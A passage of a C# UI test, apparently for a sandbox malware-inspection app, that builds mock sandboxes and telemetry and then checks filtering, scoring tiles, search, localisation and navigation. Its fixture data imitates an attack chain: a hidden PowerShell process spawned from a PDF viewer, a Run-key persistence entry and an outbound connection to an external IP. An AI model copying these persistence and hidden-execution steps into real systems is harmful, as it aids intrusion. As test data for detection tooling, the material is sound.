                    Network: new NetworkProfileConfig(NetworkIsolationMode.InternetOnly),
                    Redirection: new DeviceRedirectionSettings(),
                    SharedFolders: [],
                    Snapshots: [],
                    BorderAccentHex: "#0066CC",
                    PinnedOnHome: false,
                    CreatedAtUtc: lastUsed.AddHours(-2),
                    LastUsedAtUtc: lastUsed,
                    EnableBehaviorMonitoring: monitoring,
                    LaunchTargetPath: launchPath,
                    LaunchTargetIsDirectory: launchIsDir);

            SandboxProfile pPdf = MakeProfile("sbx-pdf", "Q4_Contract_Review.pdf", defaultTpl.Id, now.AddMinutes(-2), samplePdf, false);
            SandboxProfile pApp = MakeProfile("sbx-app", "notepad.exe", defaultTpl.Id, now.AddMinutes(-15), notepadExe, false);
            SandboxProfile pFolder = MakeProfile("sbx-folder", "Unverified_Plugin_Src", devTpl.Id, now.AddMinutes(-34), sampleFolder, true);
            SandboxProfile pWarn = MakeProfile("sbx-warn", "legacy_keygen_v2.exe", isolatedTpl.Id, now.AddMinutes(-55), cmdExe, false);
            SandboxProfile pZip = MakeProfile("sbx-zip", "invoice_batch_2026.zip", defaultTpl.Id, now.AddHours(-3), sampleZip, false);
            SandboxProfile pScript = MakeProfile("sbx-ps1", "fetch_report.ps1", devTpl.Id, now.AddDays(-1), sampleScript, false);
            SandboxProfile pDesktop = MakeProfile("sbx-desktop", "Clean Research Desktop", defaultTpl.Id, now.AddDays(-2), null, null, monitoring: false);
            SandboxProfile pTxt = MakeProfile("sbx-txt", "mystery_drop.txt", isolatedTpl.Id, now.AddDays(-4), sampleTxt, false);

            var state = new SandvisorStateDocument(
                SchemaVersion: 4,
                Settings: new SandvisorGlobalSettings(
                    DataRootPath: @"C:\Mock\Sandvisor",
                    DefaultTemplateId: defaultTpl.Id,
                    OnboardingCompleted: true,
                    UiLanguage: "en-US",
                    UiTheme: "light"),
                BaseImages: [baseImage],
                Templates: [defaultTpl, devTpl, isolatedTpl],
                Sandboxes: [pPdf, pApp, pFolder, pWarn, pZip, pScript, pDesktop, pTxt]);

            RunningSandboxInfo MakeRunning(SandboxProfile p, GuestAgentHealth health = GuestAgentHealth.Healthy) =>
                new(
                    SandboxId: p.Id,
                    ComputeSystemId: $"vm-{p.Id}",
                    Name: p.Name,
                    LifecycleMode: p.LifecycleMode,
                    State: SandboxInstanceState.Running,
                    ActiveWindowCount: 1,
                    ActiveProcessCount: 4,
                    LocalRdpTunnelPort: 50000,
                    BorderAccentHex: p.BorderAccentHex,
                    GuestUsername: "admin",
                    ProtectedPasswordBase64: "mock",
                    StartedAtUtc: p.LastUsedAtUtc,
                    TemplateId: p.TemplateId,
                    IsTelemetryEnabled: p.EnableBehaviorMonitoring ?? true,
                    AgentHealth: health,
                    LaunchTargetPath: p.LaunchTargetPath,
                    LaunchTargetIsDirectory: p.LaunchTargetIsDirectory);

            var backend = new RecordingBackendClient(
                state,
                [
                    MakeRunning(pPdf),
                    MakeRunning(pApp),
                    MakeRunning(pFolder),
                    MakeRunning(pWarn, GuestAgentHealth.Unresponsive),
                ]);

            backend.SetTelemetry(
                pPdf.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pPdf.Id,
                    SandboxName: pPdf.Name,
                    IsRunning: true,
                    CanOfflineScan: false,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(4120, 1000, "msedge.exe", @"C:\Program Files\Edge\msedge.exe", "\"msedge.exe\" Q4_Contract_Review.pdf", now.AddMinutes(-2), IsAlive: true, IsTrackedRoot: true),
                        new TelemetryProcessRecord(5804, 4120, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -w hidden", now.AddMinutes(-1), IsAlive: true),
                    ],
                    Files:
                    [
                        new TelemetryFileEvent(10, now.AddMinutes(-1), "Created", @"C:\Users\admin\AppData\Local\Temp\invoice_helper.dll", "powershell.exe", 5804, 184320, "abc", CanExtract: true),
                    ],
                    Registry:
                    [
                        new TelemetryRegistryEvent(11, now.AddMinutes(-1), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Q4Sync", "helper.exe", "powershell.exe", 5804, IsPersistence: true),
                    ],
                    Network:
                    [
                        new TelemetryNetworkEvent(12, now.AddMinutes(-1), "TCP", "185.220.101.4", null, 443, "powershell.exe", 5804, IsBlocked: true),
                    ],
                    LastSequence: 12,
                    IsMonitoringEnabled: true));

            backend.SetTelemetry(
                pApp.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pApp.Id,
                    SandboxName: pApp.Name,
                    IsRunning: true,
                    CanOfflineScan: false,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(2200, 1000, "notepad.exe", @"C:\Windows\System32\notepad.exe", "notepad.exe", now.AddMinutes(-14), IsAlive: true, IsTrackedRoot: true),
                    ],
                    Files: [],
                    Registry: [],
                    Network: [],
                    LastSequence: 2,
                    IsMonitoringEnabled: true));

            backend.SetTelemetry(
                pFolder.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pFolder.Id,
                    SandboxName: pFolder.Name,
                    IsRunning: true,
                    CanOfflineScan: false,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(3100, 1000, "explorer.exe", @"C:\Windows\explorer.exe", "explorer.exe", now.AddMinutes(-34), IsAlive: true, IsTrackedRoot: true),
                        new TelemetryProcessRecord(3150, 3100, "dotnet.exe", @"C:\Program Files\dotnet\dotnet.exe", "dotnet build", now.AddMinutes(-33), IsAlive: true),
                        new TelemetryProcessRecord(3190, 3150, "csc.exe", @"C:\Program Files\dotnet\csc.exe", "csc", now.AddMinutes(-32), IsAlive: false),
                    ],
                    Files:
                    [
                        new TelemetryFileEvent(20, now.AddMinutes(-32), "Created", @"C:\Users\admin\Desktop\plugin_out.dll", "csc.exe", 3190, 65536, "def1", CanExtract: true),
                        new TelemetryFileEvent(21, now.AddMinutes(-31), "Created", @"C:\Users\admin\Desktop\plugin_out.pdb", "csc.exe", 3190, 32768, "def2", CanExtract: true),
                    ],
                    Registry: [],
                    Network: [],
                    LastSequence: 21,
                    IsMonitoringEnabled: true));

            backend.SetTelemetry(
                pZip.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pZip.Id,
                    SandboxName: pZip.Name,
                    IsRunning: false,
                    CanOfflineScan: true,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(5100, 1000, "7zFM.exe", @"C:\Program Files\7-Zip\7zFM.exe", "7zFM.exe", now.AddHours(-3), IsAlive: false, IsTrackedRoot: true),
                        new TelemetryProcessRecord(5120, 5100, "setup.exe", @"C:\Users\admin\Temp\setup.exe", "setup.exe", now.AddHours(-3), IsAlive: false),
                    ],
                    Files:
                    [
                        new TelemetryFileEvent(30, now.AddHours(-3), "Created", @"C:\Users\admin\Desktop\invoice_01.pdf", "7zFM.exe", 5100, 12000, "aaa1", CanExtract: true),
                        new TelemetryFileEvent(31, now.AddHours(-3), "Created", @"C:\Users\admin\Desktop\invoice_02.pdf", "7zFM.exe", 5100, 14000, "aaa2", CanExtract: true),
                        new TelemetryFileEvent(32, now.AddHours(-3), "Created", @"C:\Users\admin\Desktop\invoice_03.pdf", "7zFM.exe", 5100, 16000, "aaa3", CanExtract: true),
                    ],
                    Registry: [],
                    Network: [],
                    LastSequence: 32,
                    IsMonitoringEnabled: true));

            backend.SetTelemetry(
                pScript.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pScript.Id,
                    SandboxName: pScript.Name,
                    IsRunning: false,
                    CanOfflineScan: true,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(6100, 1000, "pwsh.exe", @"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh fetch_report.ps1", now.AddDays(-1), IsAlive: false, IsTrackedRoot: true),
                    ],
                    Files:
                    [
                        new TelemetryFileEvent(40, now.AddDays(-1), "Created", @"C:\Users\admin\Desktop\report.csv", "pwsh.exe", 6100, 8192, "bbb1", CanExtract: true),
                    ],
                    Registry: [],
                    Network:
                    [
                        new TelemetryNetworkEvent(41, now.AddDays(-1), "TCP", "198.51.100.12", null, 443, "pwsh.exe", 6100, IsBlocked: true),
                        new TelemetryNetworkEvent(42, now.AddDays(-1), "TCP", "198.51.100.13", null, 443, "pwsh.exe", 6100, IsBlocked: true),
                    ],
                    LastSequence: 42,
                    IsMonitoringEnabled: true));

            backend.SetTelemetry(
                pWarn.Id,
                new SandboxTelemetrySnapshot(
                    SandboxId: pWarn.Id,
                    SandboxName: pWarn.Name,
                    IsRunning: true,
                    CanOfflineScan: false,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new TelemetryProcessRecord(1844, 1000, "cmd.exe", @"C:\Windows\System32\cmd.exe", "cmd.exe", now.AddMinutes(-50), IsAlive: true, IsTrackedRoot: true),
                    ],
                    Files: [],
                    Registry: [],
                    Network: [],
                    LastSequence: 1,
                    IsMonitoringEnabled: true,
                    AgentHealth: GuestAgentHealth.Unresponsive));

            static DetectionAnalysisResponse MakeScoreAnalysis(string sandboxId, int score, DetectionVerdict verdict) =>
                new(
                    SandboxId: sandboxId,
                    BootSeq: 1,
                    AnalysisRevision: 1,
                    HasData: true,
                    IsLegacyUnscored: false,
                    CurrentSafetyScore: score,
                    LowestSafetyScore: score,
                    LowestSafetyScoreElapsedSec: 15.0,
                    Verdict: verdict,
                    HardCeiling: 100,
                    HasCoverageGap: false,
                    CoverageGapReason: null,
                    ActiveElapsedSec: 30.0,
                    BenignRadarAxes: [],
                    MaliciousRadarAxes: [],
                    AttckHits: [],
                    Slices: [],
                    Findings: [],
                    ActiveDecisionModelName: "Built-in",
                    IsUsingOfflineBaseline: true,
                    DecisionCallsUsed: 0,
                    DecisionCallBudget: 24);

            backend.SetDetectionAnalysis(pPdf.Id, MakeScoreAnalysis(pPdf.Id, 12, DetectionVerdict.Malicious));
            backend.SetDetectionAnalysis(pApp.Id, MakeScoreAnalysis(pApp.Id, 96, DetectionVerdict.Safe));
            backend.SetDetectionAnalysis(pFolder.Id, MakeScoreAnalysis(pFolder.Id, 52, DetectionVerdict.Suspicious));
            backend.SetDetectionAnalysis(pZip.Id, MakeScoreAnalysis(pZip.Id, 88, DetectionVerdict.Safe));
            backend.SetDetectionAnalysis(pScript.Id, MakeScoreAnalysis(pScript.Id, 19, DetectionVerdict.Malicious));

            using var iconCache = new SandboxLaunchIconCache(cacheDirectory: iconCacheDir);
            using var rail = new RecordingRailSessionController();
            using var viewModel = new MainViewModel(backend, rail, launchIconCache: iconCache);
            viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
            var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
            window.Show();
            try
            {
                await viewModel.RefreshStateAsync();
                viewModel.NavigateInspectorCommand.Execute(null);
                await viewModel.Inspector.RefreshOverviewCoreAsync();
                PumpUi(window);

                // Wait briefly for real background STA host Explorer icon extraction to populate bitmaps.
                DateTime iconDeadline = DateTime.UtcNow.AddSeconds(5);
                while (viewModel.Inspector.Sandboxes.Any(static s => s.LaunchIconBitmap is null)
                    && DateTime.UtcNow < iconDeadline)
                {
                    await Task.Delay(30);
                    PumpUi(window);
                }

                // 1. Lands on Level 1 Unified Showcase with Apps-style header subtitle, status SegTrack (4 running / 4 stopped), and score filter.
                Assert.True(viewModel.Inspector.IsOverviewMode);
                Assert.True(viewModel.Inspector.ShowOverviewStage);
                Assert.False(viewModel.Inspector.ShowDetailStage);
                Assert.Equal(8, viewModel.Inspector.OverviewSandboxes.Count);
                Assert.Equal(8, viewModel.Inspector.TotalOverviewCount);
                Assert.Equal(4, viewModel.Inspector.RunningOverviewCount);
                Assert.Equal(4, viewModel.Inspector.StoppedOverviewCount);
                Assert.True(viewModel.Inspector.IsOverviewFilterAll);
                Assert.All(viewModel.Inspector.Sandboxes, static s => Assert.NotNull(s.LaunchIconBitmap));

                // Verify Variant E editorial score-only rules on specimen tiles while preserving rich hover tooltip metadata.
                InspectorSandboxOption pdfOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pPdf.Id);
                InspectorSandboxOption appOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pApp.Id);
                InspectorSandboxOption folderOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pFolder.Id);
                InspectorSandboxOption warnOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pWarn.Id);
                InspectorSandboxOption zipOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pZip.Id);
                InspectorSandboxOption scriptOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pScript.Id);
                InspectorSandboxOption deskOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pDesktop.Id);
                InspectorSandboxOption txtOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pTxt.Id);

                Assert.True(pdfOpt.ShowScoreRow);
                Assert.True(pdfOpt.IsSafetyScoreDanger);
                Assert.Equal("12", pdfOpt.SafetyScoreNumberText);
                Assert.Equal(Loc.Instance.InspectorVerdictMalicious, pdfOpt.SafetyVerdictShortText);
                Assert.Contains("12", pdfOpt.SpecimenTooltip, StringComparison.Ordinal);
                Assert.Contains(pdfOpt.ProcessCountText, pdfOpt.SpecimenTooltip, StringComparison.Ordinal);
                Assert.Contains(pdfOpt.ExtractableArtifactsText, pdfOpt.SpecimenTooltip, StringComparison.Ordinal);
                Assert.True(appOpt.ShowScoreRow);
                Assert.True(appOpt.IsSafetyScoreGood);
                Assert.Equal(Loc.Instance.InspectorVerdictSafe, appOpt.SafetyVerdictShortText);
                Assert.True(folderOpt.ShowScoreRow);
                Assert.True(folderOpt.IsSafetyScoreWarn);
                Assert.Equal(Loc.Instance.InspectorVerdictSuspicious, folderOpt.SafetyVerdictShortText);
                Assert.Equal(2, folderOpt.ExtractableArtifactCount);
                Assert.True(warnOpt.IsAgentUnresponsive);
                Assert.False(warnOpt.ShowScoreRow);
                Assert.True(zipOpt.IsSafetyScoreGood);
                Assert.True(scriptOpt.IsSafetyScoreDanger);
                Assert.True(deskOpt.IsUnmonitored);
                Assert.True(deskOpt.ShowUnmonitoredIcon);
                Assert.False(deskOpt.ShowScoreRow);
                Assert.True(txtOpt.ShowPendingScore);
                Assert.Equal(Loc.Instance.InspectorVerdictUnknown, txtOpt.SafetyVerdictShortText);

                InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
                Assert.Empty(inspectorView.GetVisualDescendants().OfType<BehaviorGraphCanvas>());

                // Verify Apps-style subtitle header, status SegTrack without any status dots, uniform Borderless C1 tiles
                // without any running status dots on tiles, and SpecimenScoreControl per tile.
                InspectorOverviewView overviewView = FindSingleDescendant<InspectorOverviewView>(inspectorView);
                TextBlock headerSubtitle = Assert.IsType<TextBlock>(overviewView.FindControl<TextBlock>("OverviewHeaderSubtitle"));
                Assert.True(headerSubtitle.IsVisible);
                Assert.Equal(Loc.Instance.InspectorOverviewHeaderDesc, headerSubtitle.Text);

                Border statusTrack = Assert.IsType<Border>(overviewView.FindControl<Border>("OverviewStatusFilterTrack"));
                Assert.Empty(statusTrack.GetVisualDescendants().OfType<Avalonia.Controls.Shapes.Ellipse>());

                ItemsControl unifiedItemsControl = Assert.IsType<ItemsControl>(overviewView.FindControl<ItemsControl>("OverviewItemsControl"));
                Assert.Empty(unifiedItemsControl.GetVisualDescendants().OfType<Avalonia.Controls.Shapes.Ellipse>());

                List<Button> specimenButtons = unifiedItemsControl
                    .GetVisualDescendants()
                    .OfType<Button>()
                    .Where(static b => b.Classes.Contains("OverviewSpecimen"))
                    .ToList();
                Assert.Equal(8, specimenButtons.Count);
                Assert.All(specimenButtons, static b =>
                {
                    Assert.Equal(new CornerRadius(10), b.CornerRadius);
                    Assert.Equal(Brushes.Transparent, b.BorderBrush);
                    Assert.Equal(Brushes.Transparent, b.Background);
                });
                Assert.Equal(8, unifiedItemsControl.GetVisualDescendants().OfType<SpecimenScoreControl>().Count());

                // Capture Light showcase.
                viewModel.Notifications.Clear();
                CaptureIfRequested(window, screenshotDir, "inspector-overview-c1-light.png");

                // Dark theme showcase.
                viewModel.Settings.SetThemeDarkCommand.Execute(null);
                await viewModel.Settings.WaitForPendingSaveAsync();
                PumpUi(window);
                CaptureIfRequested(window, screenshotDir, "inspector-overview-c1-dark.png");

                // Compact 820x560 Light showcase + zero toolbar clipping across en-US and ja-JP.
                viewModel.Settings.SetThemeLightCommand.Execute(null);
                await viewModel.Settings.WaitForPendingSaveAsync();
                window.Width = 820;
                window.Height = 560;
                PumpUi(window);

                Button overviewRefreshBtn = Assert.IsType<Button>(overviewView.FindControl<Button>("OverviewRefreshButton"));
                foreach (string lang in new[] { SandvisorLocalizer.EnglishLanguageCode, SandvisorLocalizer.JapaneseLanguageCode })
                {
                    SandvisorLocalizer.SetLanguage(lang);
                    viewModel.Inspector.RefreshLocalizedText();
                    PumpUi(window);
                    Point? refreshRight = overviewRefreshBtn.TranslatePoint(new Point(overviewRefreshBtn.Bounds.Width, 0), overviewView);
                    Assert.NotNull(refreshRight);
                    Assert.True(
                        refreshRight.Value.X <= overviewView.Bounds.Width + 0.5,
                        $"OverviewRefreshButton clipped at 820x560 ({lang}): right={refreshRight.Value.X:F1}, viewWidth={overviewView.Bounds.Width:F1}");
                }

                SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
                viewModel.Inspector.RefreshLocalizedText();
                PumpUi(window);
                Assert.Equal(Loc.Instance.InspectorVerdictMalicious, pdfOpt.SafetyVerdictShortText);
                CaptureIfRequested(
                    window,
                    screenshotDir,
                    "inspector-overview-c1-compact-820.png",
                    minWidth: 800,
                    minHeight: 500);

                // Restore default viewport & English locale for interaction checks.
                window.Width = 1160;
                window.Height = 700;
                SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
                viewModel.Inspector.RefreshLocalizedText();
                PumpUi(window);

                // 2. Status SegTrack (All / Running / Stopped) & Score Band ComboBox (All / High risk / Suspicious / Safe).
                viewModel.Inspector.SetOverviewFilterRunningCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewFilterRunning);
                Assert.Equal(4, viewModel.Inspector.OverviewSandboxes.Count);
                Assert.All(viewModel.Inspector.OverviewSandboxes, static s => Assert.True(s.IsRunning));
                Assert.False(viewModel.Inspector.CanEnterOverviewEditMode);
                CaptureIfRequested(window, screenshotDir, "inspector-overview-running-light.png");

                viewModel.Inspector.SetOverviewFilterStoppedCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewFilterStopped);
                Assert.Equal(4, viewModel.Inspector.OverviewSandboxes.Count);
                Assert.All(viewModel.Inspector.OverviewSandboxes, static s => Assert.False(s.IsRunning));
                Assert.True(viewModel.Inspector.CanEnterOverviewEditMode);

                viewModel.Inspector.SetOverviewFilterAllCommand.Execute(null);
                viewModel.Inspector.SelectedOverviewScoreFilter = viewModel.Inspector.OverviewScoreFilterOptions
                    .Single(static o => o.Value == InspectorOverviewScoreFilter.Malicious);
                PumpUi(window);
                Assert.Equal(2, viewModel.Inspector.OverviewSandboxes.Count);
                Assert.All(viewModel.Inspector.OverviewSandboxes, static s => Assert.True(s.IsSafetyScoreDanger));
                CaptureIfRequested(window, screenshotDir, "inspector-overview-highrisk-light.png");

                viewModel.Inspector.SelectedOverviewScoreFilter = viewModel.Inspector.OverviewScoreFilterOptions
                    .Single(static o => o.Value == InspectorOverviewScoreFilter.Suspicious);
                PumpUi(window);
                Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pFolder.Id);

                viewModel.Inspector.SelectedOverviewScoreFilter = viewModel.Inspector.OverviewScoreFilterOptions
                    .Single(static o => o.Value == InspectorOverviewScoreFilter.Safe);
                PumpUi(window);
                Assert.Equal(2, viewModel.Inspector.OverviewSandboxes.Count);
                Assert.All(viewModel.Inspector.OverviewSandboxes, static s => Assert.True(s.IsSafetyScoreGood));

                // Regression (R1-F1): mutating SafetyScore via Detail ApplySummaryAsync while Safe filter is active
                // must immediately re-filter OverviewSandboxes rather than leaving a Malicious card under Safe.
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(appOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                backend.SetDetectionAnalysis(pApp.Id, MakeScoreAnalysis(pApp.Id, 15, DetectionVerdict.Malicious));
                await viewModel.Inspector.RefreshTelemetryAsync();
                viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
                await viewModel.Inspector.RefreshOverviewCoreAsync();
                PumpUi(window);
                Assert.DoesNotContain(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pApp.Id);
                Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pZip.Id);

                // Restore pApp score back to Safe (96) for remaining assertions.
                backend.SetDetectionAnalysis(pApp.Id, MakeScoreAnalysis(pApp.Id, 96, DetectionVerdict.Safe));
                await viewModel.Inspector.RefreshOverviewCoreAsync();
                PumpUi(window);
                Assert.Equal(2, viewModel.Inspector.OverviewSandboxes.Count);

                // Combined filter -> empty state -> Show all resets status, score, and search cleanly.
                viewModel.Inspector.SetOverviewFilterStoppedCommand.Execute(null);
                viewModel.Inspector.SelectedOverviewScoreFilter = viewModel.Inspector.OverviewScoreFilterOptions
                    .Single(static o => o.Value == InspectorOverviewScoreFilter.Suspicious);
                PumpUi(window);
                Assert.True(viewModel.Inspector.ShowOverviewFilterEmpty);
                viewModel.Inspector.ClearOverviewFiltersCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewFilterAll);
                Assert.False(viewModel.Inspector.HasOverviewScoreFilter);
                Assert.Equal(8, viewModel.Inspector.OverviewSandboxes.Count);

                // Verify unmonitored running sandbox suppresses score row behind EyeOff icon.
                bool originalPdfMonitoring = pdfOpt.IsMonitoringEnabled;
                pdfOpt.IsMonitoringEnabled = false;
                Assert.False(pdfOpt.ShowScoreRow);
                Assert.True(pdfOpt.ShowUnmonitoredIcon);
                pdfOpt.IsMonitoringEnabled = originalPdfMonitoring;
                Assert.True(pdfOpt.ShowScoreRow);
                Assert.False(pdfOpt.ShowUnmonitoredIcon);

                // 3. Inline search filters live while retaining TextBox focus across transitions + Escape clears.
                TextBox searchBox = Assert.IsType<TextBox>(overviewView.FindControl<TextBox>("OverviewSearchBox"));
                Assert.True(searchBox.Focus());
                PumpUi(window);
                Assert.True(searchBox.IsFocused);

                viewModel.Inspector.OverviewSearchText = "invoice";
                PumpUi(window);
                Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pZip.Id);
                Assert.True(searchBox.IsFocused);

                viewModel.Inspector.OverviewSearchText = "does-not-exist-xyz";
                PumpUi(window);
                Assert.True(viewModel.Inspector.ShowOverviewFilterEmpty);
                Assert.True(searchBox.IsFocused);

                // Verify MatchesOverviewSearch matches renamed directory launch targets even with trailing backslash.
                string originalFolderName = folderOpt.Name;
                string? originalFolderTarget = folderOpt.LaunchTargetPath;
                folderOpt.Name = "Renamed Workspace";
                folderOpt.LaunchTargetPath = sampleFolder + Path.DirectorySeparatorChar;
                viewModel.Inspector.OverviewSearchText = "Unverified_Plugin_Src";
                PumpUi(window);
                Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == pFolder.Id);
                folderOpt.Name = originalFolderName;
                folderOpt.LaunchTargetPath = originalFolderTarget;

                window.KeyPress(Key.Escape, RawInputModifiers.None, PhysicalKey.Escape, null);
                PumpUi(window);
                Assert.False(viewModel.Inspector.HasOverviewSearchText);
                Assert.Equal(8, viewModel.Inspector.OverviewSandboxes.Count);

                // 4. Single-click specimen -> enters Level 2 Detail View (Behavior Detections default) with Back button + Icon Dropdown.
                //    Graph physics timer stays false at idle (0% CPU at rest) and starts strictly during active drag/physics.
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(pdfOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);

                Assert.True(viewModel.Inspector.IsDetailMode);
                Assert.True(viewModel.Inspector.ShowDetailStage);
                Assert.Equal(pPdf.Id, viewModel.Inspector.SelectedSandbox?.SandboxId);
                Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
                Assert.Empty(inspectorView.GetVisualDescendants().OfType<BehaviorGraphCanvas>());

                viewModel.Inspector.SelectTabGraphCommand.Execute(null);
                PumpUi(window);
                BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
                Assert.False(graphCanvas.IsAnimationTimerRunning);

                BehaviorGraphNode dragNode = viewModel.Inspector.GraphModel.Nodes.First(n => n.Kind == BehaviorGraphNodeKind.Process);
                Point? canvasOriginForDrag = graphCanvas.TranslatePoint(new Point(0, 0), window);
                Assert.NotNull(canvasOriginForDrag);
                Point dragStart = canvasOriginForDrag.Value + graphCanvas.WorldToScreen(dragNode.CurrentPosition);
                Point dragEnd = dragStart + new Point(20, 12);
                window.MouseDown(dragStart, MouseButton.Left, RawInputModifiers.None);
                window.MouseMove(dragEnd, RawInputModifiers.None);
                PumpUi(window);
                Assert.True(graphCanvas.IsAnimationTimerRunning);
                window.MouseUp(dragEnd, MouseButton.Left, RawInputModifiers.None);
                PumpUi(window);

                Button backBtn = Assert.IsType<Button>(inspectorView.FindControl<Button>("InspectorBackToOverviewButton"));
                Assert.True(backBtn.IsVisible);
                CaptureIfRequested(window, screenshotDir, "inspector-detail-with-back-light.png");

                // 4b. Tab-memory rule: exiting to Overview and re-opening the SAME instance preserves the active tab (Graph);
                //     opening a DIFFERENT instance resets back to the default first tab (Behavior Detections).
                viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewMode);

                viewModel.Inspector.OpenSandboxDetailCommand.Execute(pdfOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);
                Assert.Equal(pPdf.Id, viewModel.Inspector.SelectedSandbox?.SandboxId);
                Assert.Equal(InspectorTab.Graph, viewModel.Inspector.SelectedTab);

                viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
                PumpUi(window);
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(folderOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);
                Assert.Equal(pFolder.Id, viewModel.Inspector.SelectedSandbox?.SandboxId);
                Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);

                // Also verify promoted table tab preserves for same instance and resets for different instance.
                viewModel.Inspector.SelectTabNetworkCommand.Execute(null);
                await viewModel.Inspector.WaitForPendingPageQueryAsync();
                PumpUi(window);
                Assert.Equal(InspectorTab.Network, viewModel.Inspector.SelectedTab);

                viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
                PumpUi(window);
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(folderOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);
                Assert.Equal(InspectorTab.Network, viewModel.Inspector.SelectedTab);

                // 5. Dropdown switches sandbox directly inside Level 2 without going back -> resets to Behavior Detections.
                viewModel.Inspector.SelectedSandbox = appOpt;
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsDetailMode);
                Assert.Equal(pApp.Id, viewModel.Inspector.SelectedSandbox?.SandboxId);
                Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);

                // Verify L4: Ctrl+Alt+Left must NOT trigger Alt+Left back navigation.
                window.KeyPress(Key.Left, RawInputModifiers.Control | RawInputModifiers.Alt, PhysicalKey.ArrowLeft, null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsDetailMode);

                // 6. Alt+Left returns from Level 2 -> Level 1 and stops graph animation timer.
                window.KeyPress(Key.Left, RawInputModifiers.Alt, PhysicalKey.ArrowLeft, null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewMode);
                Assert.False(graphCanvas.IsAnimationTimerRunning);

                // 7. Re-clicking active Inspector sidebar item from Level 2 also returns cleanly to Level 1.
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(pdfOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsDetailMode);

                viewModel.NavigateInspectorCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewMode);

                // 8. Verify SandboxLaunchIconCache persisted real Explorer PNG to isolated disk cache and serves it
                //    even after the original host file is deleted, then prunes stale sandbox entries cleanly.
                Assert.True(File.Exists(Path.Combine(iconCacheDir, $"{pPdf.Id}.png")));
                File.Delete(samplePdf);

                int reextractCalls = 0;
                var diskHitReady = new TaskCompletionSource<bool>(TaskCreationOptions.RunContinuationsAsynchronously);
                using (var reopenedCache = new SandboxLaunchIconCache(
                    iconCacheDir,
                    (path, isDir) =>
                    {
                        Interlocked.Increment(ref reextractCalls);
                        return HostShellIconExtractor.TryExtractIconPngOnCurrentStaThread(path, isDir);
                    }))
                {
                    reopenedCache.RequestIcon(pPdf.Id, samplePdf, isDirectory: false, fallbackProcessIconBase64: null, (_, bmp) =>
                    {
                        if (bmp is not null)
                        {
                            diskHitReady.TrySetResult(true);
                        }
                    });
                    Assert.True(await diskHitReady.Task.WaitAsync(TimeSpan.FromSeconds(5)));
                    Assert.Equal(0, Volatile.Read(ref reextractCalls));

                    reopenedCache.PruneUnusedDiskEntries([pApp.Id]);
